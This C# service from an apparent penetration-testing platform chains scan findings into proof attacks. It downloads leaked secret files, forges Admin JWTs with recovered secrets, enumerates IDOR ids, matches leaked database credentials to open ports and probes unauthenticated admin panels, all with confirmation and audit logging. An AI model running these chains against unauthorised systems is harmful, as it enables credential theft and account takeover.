using System.Net;
using RadTestSecurity.Api.Exploracao;
using RadTestSecurity.Api.Models;
using RadTestSecurity.Api.Recon;
using RadTestSecurity.Api.Repositories;
using RadTestSecurity.Api.Workers;

namespace RadTestSecurity.Api.Services;

public class IniciarExploracaoForm
{
    public int AlvoId { get; set; }
    public List<string> Cadeias { get; set; } = CadeiasExploracao.Todas.ToList();
    public bool ConfirmacaoExplicita { get; set; }
}

public interface IExploracaoService
{
    Task<int> IniciarAsync(IniciarExploracaoForm aForm, int aUsuarioId, string? aPapel);
    Task<RunExploracao?> BuscarAsync(int aId);
    Task<List<RunExploracao>> ListarPorAlvoAsync(int aAlvoId);
    Task<bool> CancelarAsync(int aId, int aUsuarioId);
    Task ExecutarAsync(int aRunId, CancellationToken aCt);
}

public class ExploracaoService(
    IExploracaoRepository aRepo,
    IAlvoRepository aAlvoRepo,
    IAchadoRepository aAchadoRepo,
    IAuditRepository aAuditRepo,
    ExploracaoWorker aWorker) : IExploracaoService
{
    public async Task<int> IniciarAsync(IniciarExploracaoForm aForm, int aUsuarioId, string? aPapel)
    {
        if (!aForm.ConfirmacaoExplicita)
            throw new InvalidOperationException("Confirmação obrigatória: a exploração faz requisições de prova contra o alvo.");
        var desconhecidas = aForm.Cadeias.Except(CadeiasExploracao.Todas).ToList();
        if (desconhecidas.Count > 0)
            throw new InvalidOperationException($"Cadeia inválida: {string.Join(", ", desconhecidas)}.");

        var alvo = await aAlvoRepo.BuscarPorIdAsync(aForm.AlvoId)
            ?? throw new KeyNotFoundException($"Alvo {aForm.AlvoId} não encontrado.");

        var runId = await aRepo.CriarAsync(new RunExploracao
        {
            AlvoId = alvo.Id,
            CadeiasJson = System.Text.Json.JsonSerializer.Serialize(aForm.Cadeias),
            IniciadoPorId = aUsuarioId,
        });

        await aAuditRepo.RegistrarAsync(new AuditLog
        {
            UsuarioId = aUsuarioId, Acao = "IniciarExploracao", AlvoId = alvo.Id, AlvoNome = alvo.Nome,
            RunId = runId, RunTipo = "Exploracao", Detalhes = string.Join(", ", aForm.Cadeias),
        });

        aWorker.Enqueue(runId);
        return runId;
    }

    public Task<RunExploracao?> BuscarAsync(int aId) => aRepo.BuscarAsync(aId);
    public Task<List<RunExploracao>> ListarPorAlvoAsync(int aAlvoId) => aRepo.ListarPorAlvoAsync(aAlvoId);

    public async Task<bool> CancelarAsync(int aId, int aUsuarioId)
    {
        var ok = await aRepo.CancelarAsync(aId);
        if (ok)
            await aAuditRepo.RegistrarAsync(new AuditLog
            {
                UsuarioId = aUsuarioId, Acao = "CancelarExploracao", RunId = aId, RunTipo = "Exploracao",
            });
        return ok;
    }

    // ─── Execução ───────────────────────────────────────────────

    public async Task ExecutarAsync(int aRunId, CancellationToken aCt)
    {
        var run = await aRepo.BuscarAsync(aRunId);
        if (run == null || run.Status is not ("Aguardando" or "Rodando")) return;

        var alvo = await aAlvoRepo.BuscarPorIdAsync(run.AlvoId)
            ?? throw new InvalidOperationException("Alvo não encontrado.");
        var baseUrl = UrlAlvo.Normalizar(alvo.UrlBase);
        if (!Uri.TryCreate(baseUrl, UriKind.Absolute, out _))
            throw new InvalidOperationException("URL do alvo inválida para exploração.");

        var cadeias = System.Text.Json.JsonSerializer.Deserialize<List<string>>(run.CadeiasJson ?? "[]") ?? [];
        var abertos = await aAchadoRepo.ListarPorAlvoAsync(alvo.Id, "Aberto", null);
        var passos = new List<ExploracaoPasso>();
        var ordem = 0;

        await aRepo.AtualizarProgressoAsync(aRunId, 5, "Rodando");

        // Segredo exposto: baixa o arquivo vazado e classifica o que ele destrava.
        var segredos = new List<SegredoExtraido>();
        var achadosSegredo = abertos.Where(a => a.Etapa == "Arquivos" && a.Cwe == "CWE-798").ToList();

        if (cadeias.Contains(CadeiasExploracao.SegredoExposto) && achadosSegredo.Count > 0)
        {
            foreach (var achado in achadosSegredo.Take(5))
            {
                if (aCt.IsCancellationRequested) break;
                var caminho = achado.Chave.Split('|')[^1];
                var resp = await ConsultasRede.GetAsync(baseUrl.TrimEnd('/') + "/" + caminho.TrimStart('/'));
                var ok = resp.Status == HttpStatusCode.OK && resp.Corpo.Length > 0;
                var extraidos = ok ? ExtratorSegredos.Extrair(resp.Corpo) : [];

                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.SegredoExposto, Ordem = ++ordem,
                    Descricao = $"Baixar {caminho} sem autenticação e extrair segredos",
                    Sucesso = ok && extraidos.Count > 0,
                    StatusHttp = (int)resp.Status,
                    Impacto = extraidos.Any(e => e.Tipo is "Banco" or "JwtSecret") ? "Critical"
                        : extraidos.Count > 0 ? "High" : "Info",
                    Evidencia = extraidos.Count == 0
                        ? $"{(int)resp.Status} — nenhum par chave/valor reconhecido."
                        : string.Join(" · ", extraidos.Select(e => $"{e.Chave}={e.ValorMascarado} [{e.Tipo}]")),
                });

                segredos.AddRange(extraidos);
            }
        }

        await aRepo.AtualizarProgressoAsync(aRunId, 35, "Rodando");

        // JWT forjado: com o segredo em mãos, monta um token de Admin e tenta rota autorizada.
        var segredoJwt = segredos.FirstOrDefault(s => s.Tipo == "JwtSecret");
        if (cadeias.Contains(CadeiasExploracao.JwtForjado) && segredoJwt != null)
        {
            var rota = alvo.Rotas.FirstOrDefault(r => r.PermiteAtaque && r.Metodo == "GET");
            if (rota == null)
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.JwtForjado, Ordem = ++ordem,
                    Descricao = "Forjar token de Admin e chamar rota autorizada", Sucesso = false,
                    Evidencia = "Nenhuma rota GET marcada para ataque no alvo.", Impacto = "Info",
                });
            else
            {
                // O segredo está mascarado; usa a versão curta apenas para log, o valor real vem do arquivo.
                var segredoReal = await RecuperarSegredoRealAsync(baseUrl, achadosSegredo, segredoJwt.Chave, aCt);
                if (segredoReal == null)
                    passos.Add(new ExploracaoPasso
                    {
                        Cadeia = CadeiasExploracao.JwtForjado, Ordem = ++ordem,
                        Descricao = "Forjar token de Admin", Sucesso = false,
                        Evidencia = "Não foi possível reler o valor real do segredo.", Impacto = "Info",
                    });
                else
                {
                    var token = ForjadorJwt.Forjar(segredoReal);
                    var semToken = await ConsultasRede.GetAsync(baseUrl.TrimEnd('/') + rota.Caminho);
                    var comToken = await ConsultasRede.GetAsync(baseUrl.TrimEnd('/') + rota.Caminho, TimeSpan.FromSeconds(10), token);

                    var passou = semToken.Status is HttpStatusCode.Unauthorized or HttpStatusCode.Forbidden
                        && comToken.Status == HttpStatusCode.OK;

                    passos.Add(new ExploracaoPasso
                    {
                        Cadeia = CadeiasExploracao.JwtForjado, Ordem = ++ordem,
                        Descricao = $"Token HS256 forjado com {segredoJwt.Chave} chamando {rota.Metodo} {rota.Caminho}",
                        Sucesso = passou, StatusHttp = (int)comToken.Status,
                        Evidencia = $"sem token: {(int)semToken.Status} · com token forjado: {(int)comToken.Status} · " +
                            $"token {ForjadorJwt.Encurtar(token)}",
                        Impacto = passou ? "Critical" : "High",
                    });
                }
            }
        }

        await aRepo.AtualizarProgressoAsync(aRunId, 55, "Rodando");

        // IDOR em massa: quantifica quantos registros um estranho lê só trocando o id.
        if (cadeias.Contains(CadeiasExploracao.IdorMassa))
        {
            var idor = abertos.FirstOrDefault(a => a.Cwe == "CWE-639" && a.Chave.Contains("GET "));
            if (idor == null)
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.IdorMassa, Ordem = ++ordem,
                    Descricao = "Enumerar ids para medir exposição", Sucesso = false,
                    Evidencia = "Nenhum achado de IDOR aberto para encadear.", Impacto = "Info",
                });
            else
            {
                var caminho = idor.Chave[(idor.Chave.IndexOf("GET ", StringComparison.Ordinal) + 4)..].Trim();
                var lidos = 0;
                for (var id = 1; id <= 15 && !aCt.IsCancellationRequested; id++)
                {
                    var alvoId = System.Text.RegularExpressions.Regex.Replace(caminho, @"\d+(?=/|$)", id.ToString());
                    if (alvoId == caminho && id > 1) break;
                    var resp = await ConsultasRede.GetAsync(baseUrl.TrimEnd('/') + alvoId, TimeSpan.FromSeconds(6), null);
                    if (resp.Status == HttpStatusCode.OK && resp.Corpo.Length > 2) lidos++;
                }
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.IdorMassa, Ordem = ++ordem,
                    Descricao = $"Enumerar {caminho} trocando o id (1..15) sem token",
                    Sucesso = lidos > 0, Evidencia = $"{lidos} de 15 ids devolveram conteúdo.",
                    Impacto = lidos > 5 ? "Critical" : lidos > 0 ? "High" : "Info",
                });
            }
        }

        await aRepo.AtualizarProgressoAsync(aRunId, 75, "Rodando");

        // Banco exposto: a porta do recon casa com a connection string vazada?
        if (cadeias.Contains(CadeiasExploracao.PortaBanco))
        {
            var banco = ExtratorSegredos.AlvoDoBanco(segredos);
            var portasAltas = abertos.Where(a => a.Etapa == "Recon" && a.Chave.StartsWith("PORTA|") && a.Severidade == "High").ToList();

            if (banco == null || portasAltas.Count == 0)
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.PortaBanco, Ordem = ++ordem,
                    Descricao = "Cruzar porta de banco com credencial vazada", Sucesso = false,
                    Evidencia = banco == null ? "Nenhuma connection string recuperada." : "Nenhuma porta de banco exposta no recon.",
                    Impacto = "Info",
                });
            else
            {
                var porta = banco.Value.Porta;
                var casou = porta != null && portasAltas.Any(p => p.Chave.EndsWith("|" + porta));
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.PortaBanco, Ordem = ++ordem,
                    Descricao = $"Connection string aponta para {banco.Value.Host}{(porta != null ? ":" + porta : "")}",
                    Sucesso = casou,
                    Evidencia = casou ? "Banco exposto E credencial vazada: combinação explorável direto."
                                      : "Credencial vazada, mas a porta não foi vista aberta no recon.",
                    Impacto = casou ? "Critical" : "Medium",
                });
            }
        }

        // Painel aberto: responde conteúdo administrativo sem login?
        if (cadeias.Contains(CadeiasExploracao.PainelAberto))
        {
            var painel = abertos.FirstOrDefault(a => a.Etapa == "Recon" && a.Chave.StartsWith("/"));
            if (painel == null)
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.PainelAberto, Ordem = ++ordem,
                    Descricao = "Abrir painel sem autenticação", Sucesso = false,
                    Evidencia = "Nenhum painel apontado pelo recon.", Impacto = "Info",
                });
            else
            {
                var caminho = painel.Chave.Split('|')[0];
                var resp = await ConsultasRede.GetAsync(baseUrl.TrimEnd('/') + caminho, TimeSpan.FromSeconds(10), null);
                var aberto = resp.Status == HttpStatusCode.OK && resp.Corpo.Length > 200;
                passos.Add(new ExploracaoPasso
                {
                    Cadeia = CadeiasExploracao.PainelAberto, Ordem = ++ordem,
                    Descricao = $"Abrir {caminho} sem token", Sucesso = aberto, StatusHttp = (int)resp.Status,
                    Evidencia = aberto ? $"{caminho} entregou {resp.Corpo.Length} bytes sem login." : $"Respondeu {(int)resp.Status}.",
                    Impacto = aberto ? "High" : "Info",
                });
            }
        }

        var total = await aRepo.AdicionarPassosAsync(aRunId, passos);
        var sucesso = passos.Count(p => p.Sucesso);
        await aRepo.ConcluirAsync(aRunId, "Concluido", Narrativa(passos), total, sucesso);
    }

    private static async Task<string?> RecuperarSegredoRealAsync(
        string aBaseUrl, List<Achado> aAchados, string aChave, CancellationToken aCt)
    {
        foreach (var achado in aAchados.Take(5))
        {
            if (aCt.IsCancellationRequested) break;
            var caminho = achado.Chave.Split('|')[^1];
            var resp = await ConsultasRede.GetAsync(aBaseUrl.TrimEnd('/') + "/" + caminho.TrimStart('/'));
            if (resp.Status != HttpStatusCode.OK) continue;

            var linha = resp.Corpo.Split('\n')
                .FirstOrDefault(l => l.Contains(aChave, StringComparison.OrdinalIgnoreCase));
            if (linha == null) continue;

            var valor = linha[(linha.IndexOf(aChave, StringComparison.OrdinalIgnoreCase) + aChave.Length)..]
                .TrimStart('=', ':', ' ', '"', '\'').TrimEnd('"', '\'', '\r', ',', ';');
            if (valor.Length >= 8) return valor;
        }
        return null;
    }

    private static string Narrativa(List<ExploracaoPasso> aPassos)
    {
        var ok = aPassos.Where(p => p.Sucesso).ToList();
        if (ok.Count == 0) return "Nenhuma cadeia fechou: nada explorável a partir dos achados atuais.";
        var linhas = new List<string> { $"{ok.Count} cadeia(s) explorada(s) com sucesso." };
        linhas.AddRange(ok.Select(p => $"• [{p.Impacto}] {p.Cadeia}: {p.Descricao}"));
        return string.Join("\n", linhas);
    }
}
